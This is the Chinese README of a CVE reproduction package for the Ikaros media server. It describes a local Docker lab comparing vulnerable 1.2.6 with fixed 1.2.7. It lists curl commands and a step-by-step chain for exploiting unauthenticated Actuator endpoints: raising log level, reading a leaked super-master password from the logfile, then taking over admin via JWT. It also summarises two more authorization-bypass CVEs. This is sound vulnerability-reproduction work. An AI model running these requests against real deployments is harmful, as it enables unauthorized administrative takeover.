# Ikaros 1.2.6 —— 复现镜像 + CVE-2026-156925 复现交付

本目录是交付根目录：一个 Ikaros **1.2.6** 通用复现镜像（`role=repro`，容器内同时带 1.2.7 修复版作对照），
以及 CVE-2026-156925（`/actuator/**` 未匹配任何 Spring Security filter chain → 未认证访问 Actuator 管理端点、
改 logger 级别、从 `/actuator/logfile` 读明文 super-master 口令并接管 `/console` 管理接口）的
PoC、抓包证据与复现报告。

- 交付契约：`MANIFEST.json`（镜像 digest、tar_sha256/tar_bytes、CVE 条目、nonce、PCAP 绑定）
- 种子漏洞报告：`REPORT-CVE-2026-156925.md`；PoC `poc/cve-2026-156925.py`；
  证据 `evidence/CVE-2026-156925.pcap`、`evidence/SHA256SUMS`、`evidence/MAP.tsv`
- 扩展候选文档：`docs/CVE-2026-156925-nvd-candidates.md`（关键词 `ikaros`，命中 5、候选 4、已选 2，扩展复现 2 条均 PASS）
  - CVE-2026-157915 —— Subsonic 兼容 `/rest/**` API 缺失认证（`DefaultSubsonicService.authenticate()` 放行任意凭据）：
    `poc/cve-2026-157915.py`、`evidence/CVE-2026-157915.pcap`、`REPORT-CVE-2026-157915.md`
  - CVE-2026-156926 —— `RequestAuthorizationManager` 子串匹配越权，窄权限用户自授 MASTER：
    `poc/cve-2026-156926.py`、`evidence/CVE-2026-156926.pcap`、`REPORT-CVE-2026-156926.md`
- 三条 CVE 均在同一镜像 `ikaros:1.2.6` 上验证：`:9999` 为受影响 1.2.6，`:9998` 为修复版 1.2.7 对照。

## 镜像

- 交付镜像 tag：`ikaros:1.2.6`；digest：`sha256:bb879f518edf2a2e957332dbdb50170b1216f8022c30bf268193b229a1b9addb`
- 交付 tar：项目根 `ikaros_1.2.6.tar`（`tar_sha256` / `tar_bytes` 见 `MANIFEST.json`）
- 构建：`debian:bookworm-slim` + Eclipse Temurin JRE 21.0.13.1+2（官方 GitHub release tarball，jar 字节码
  major=65 → 需要 Java 21）+ PGDG `postgresql-18`（打包迁移 SQL 用 PG18 内置 `uuidv7()`）+ 两个官方 release jar：
  - `/opt/ikaros-126/ikaros-server.jar` = Ikaros v1.2.6（受影响，sha256 `3763188c6a943a13763419180d3b9d257382955687c0ec98b5d596cbad3ba566`）
  - `/opt/ikaros-127/ikaros-server.jar` = Ikaros v1.2.7（修复版对照，sha256 `285b0de1b4d6c733a373f8baa91f547d221419841809d6f1a00f7347d61c0cf3`）
- 构建文件与源码分析材料已归档到兄弟目录 `ikaros_1.2.6_build/`（不在交付目录内）。
- 镜像本身不含私有前缀；私有命名空间前缀由构建者本机决定（见下面自发现命令）。

## 导入镜像

```bash
docker load -i ikaros_1.2.6.tar
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E '^ikaros:1\.2\.6$' | head -1)
echo "$IMG"          # ikaros:1.2.6
sha256sum ikaros_1.2.6.tar   # 与 MANIFEST.json 的 image.tar_sha256 / tar_bytes 对照
```

## 启动

```bash
docker run -d --name ikaros-156925 \
  -p 127.0.0.1:29999:9999 \
  -p 127.0.0.1:29998:9998 \
  ikaros:1.2.6
# 等就绪（约 60~120 秒：initdb + 2 个 JVM 启动 + R2DBC 迁移 + 内置数据初始化）
for i in $(seq 1 90); do docker logs ikaros-156925 2>&1 | grep -q 'lab ready' && break; sleep 2; done
docker logs ikaros-156925 | tail -4
docker port ikaros-156925    # 9999/tcp -> 127.0.0.1:29999, 9998/tcp -> 127.0.0.1:29998
```

- 容器内 :9999 = **ikaros-server 1.2.6**（受影响）；:9998 = **ikaros-server 1.2.7**（修复版对照）。
- 容器内 `127.0.0.1:5432` 是本地 PostgreSQL 18（库 `ikaros126` / `ikaros127`，role `ikaros` /
  `openpostgresql`，与官方 application.yaml 默认一致），不映射到宿主。
- 两个实例都用 jar 打包的 `application.yaml` 默认值，仅命令行覆盖端口 / work-dir / 日志文件路径 / R2DBC URL：

  ```
  --server.port=9999|9998 --ikaros.work-dir=/var/lib/ikaros/126|127
  --logging.file.name=/var/lib/ikaros/126|127/logs/ikaros.log
  --spring.r2dbc.url=r2dbc:pool:postgresql://127.0.0.1:5432/ikaros126|ikaros127
  ```

  说明：1.2.6 打包 `application.yaml` 删掉了 `logging.file.name`（0.11.5 默认有，见公告参考 L42-L60），
  但 `logback-spring.xml` 仍写 `${ikaros.work-dir}/logs/ikaros.log`；镜像用标准 Spring Boot 属性
  `logging.file.name` 指向同一个文件以注册 `/actuator/logfile`。`/actuator/env`、`/actuator/loggers`
  不依赖该参数（1.2.6 默认即未认证可访问）。
- 初始 `super master` 账号 `tomoki`，口令**每次容器启动随机生成 16 位**：
  - 1.2.6 由 `MasterInitializer` 明文写进 `/var/lib/ikaros/126/logs/ikaros.log`（可经 `/actuator/logfile` 读到）
  - 1.2.7 写到 `/var/lib/ikaros/127/master-password.txt`（`-rw-------`），不再打日志
- **安全提示**：容器内是实验用的弱口令（PostgreSQL `openpostgresql`）与随机主口令，镜像只用于本地复现；
  不要发布到公网或不可信网络。

## 一键验证

```bash
curl -s --noproxy '*' -o /dev/null -w '1.2.6 anon GET /actuator/env      -> %{http_code}\n' http://127.0.0.1:29999/actuator/env       # 200（漏洞）
curl -s --noproxy '*' -o /dev/null -w '1.2.6 anon GET /api/v1/users      -> %{http_code}\n' http://127.0.0.1:29999/api/v1/users     # 401（API 链正常）
curl -s --noproxy '*' -o /dev/null -w '1.2.6 anon GET /actuator/logfile  -> %{http_code}\n' http://127.0.0.1:29999/actuator/logfile # 200（含明文主口令）
curl -s --noproxy '*' -o /dev/null -w '1.2.7 anon GET /actuator/env      -> %{http_code}\n' http://127.0.0.1:29998/actuator/env       # 401（已修复）
curl -s --noproxy '*' -o /dev/null -w '1.2.7 anon GET /actuator/logfile  -> %{http_code}\n' http://127.0.0.1:29998/actuator/logfile # 401（已修复）
```

复现 CVE-2026-156925（PoC 只读：不改配置、不删数据；唯一状态变化是把 `run.ikaros.server` logger 临时切 DEBUG 后调回 INFO）：

```bash
REPRO_NONCE=manual-nonce-156925 python3 poc/cve-2026-156925.py --target http://127.0.0.1:29999
# 末行应为：REPRO_VERDICT: PASS ...
```

一体化抓包 + nonce 绑定 + 校验（需要 dumpcap/tshark，见插件 preflight）：

```bash
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-156925.py \
  --project "$PWD" --target http://127.0.0.1:29999 --cve CVE-2026-156925 \
  --capture-filter "tcp port 29999 or tcp port 29998" --iface lo \
  --update-manifest --force
# 末行：REPRO_VERIFY: PASS（PCAP 201 帧，nonce 已回写 MANIFEST.json）
```

PoC 默认把对照实例推导为 `target 端口 - 1`（29999 → 29998），也可以用 `--control URL` 或环境变量
`IKAROS_CONTROL_URL` 指定；对照实例上 `/actuator/env`、`/actuator/logfile`、`/actuator/loggers/**`
应全部被拒（401/403）且日志里无明文口令。

清理：`docker rm -f ikaros-156925`。

## 漏洞要点（详见 REPORT-CVE-2026-156925.md）

1. 未认证 `GET /actuator/env` → 200（属性源/属性名；值被 Spring Boot 默认 `show-values=NEVER` 掩码）；
2. 未认证 `POST /actuator/loggers/run.ikaros.server {"configuredLevel":"DEBUG"}` → 204，级别 INFO→DEBUG；
3. 未认证 `GET /actuator/logfile` → 200，含 `MasterInitializer` 打印的 `=== Generated random password: <16位> for super master: tomoki ===`；
4. 用该口令 `POST /api/v1/security/auth/token/jwt/apply` → 200 拿 accessToken（控制台 SPA 登录接口），
   `GET /api/v1/users` + `Authorization: Bearer <token>` → 200 读到管理员 `tomoki`（MASTER）→ 接管。
5. 对照：错误口令 → 403；未认证 `/api/v1/users`、`/api/v1/user/me` → 401；1.2.7 上同样的 actuator 请求 → 401/403。

修复（1.2.7）：`SecurityConfiguration` 新增 `@Order(HIGHEST_PRECEDENCE)` 的 `actuatorFilterChain`
（`/actuator`、`/actuator/info|health` 仅已登录用户，其余走 `RequestAuthorizationManager`），端点暴露收敛为
`health,info`，初始 MASTER 口令改为写入仅属主可读写的 `master-password.txt`、不再输出到日志
（CHANGELOG 1.2.7：GHSA-8wch-8qwh-4r87 / GHSA-xpr3-8792-cff9 / GHSA-fc3f-ghww-2r4r）。

## 复现状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-156925 | PASS | 201 | evidence/CVE-2026-156925.pcap | poc/cve-2026-156925.py | REPORT-CVE-2026-156925.md | Ikaros 1.2.6 anon /actuator/env=200 + POST /actuator/loggers=204(INFO->DEBUG) + /actuator/logfile=200 leaked 16-char super-master pwd -> JWT apply=200 -> Bearer /api/v1/users=200 (tomoki); anon /api/v1/users=401; fixed 1.2.7 actuator=401/403 |
| CVE-2026-157915 | PASS | 135 | evidence/CVE-2026-157915.pcap | poc/cve-2026-157915.py | REPORT-CVE-2026-157915.md | Ikaros 1.2.6: anon /rest/ping.view status=ok, /rest/getArtists status=ok, anon /rest/createPlaylist created playlist owner=admin + /rest/getPlaylists shows it + /rest/deletePlaylist removed it; anon /api/v1/users=401; fixed 1.2.7 same /rest calls all failed error code 40 |
| CVE-2026-156926 | PASS | 379 | evidence/CVE-2026-156926.pcap | poc/cve-2026-156926.py | REPORT-CVE-2026-156926.md | Ikaros 1.2.6: user atk-a3f464364bd0 granted only /api/v1/user/** + HTTP_** -> GET /api/v1/users=200 (enumerated 2 users), GET /api/v1/user/role/userId/{master}=200 (MASTER role id), POST /api/v1/user/roles=self->MASTER=200, GET /api/v1/roles 403->200, MASTER authority ALL/*/* readable; fixed 1.2.7 same calls all 403 |

总计 3 条：PASS=3 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
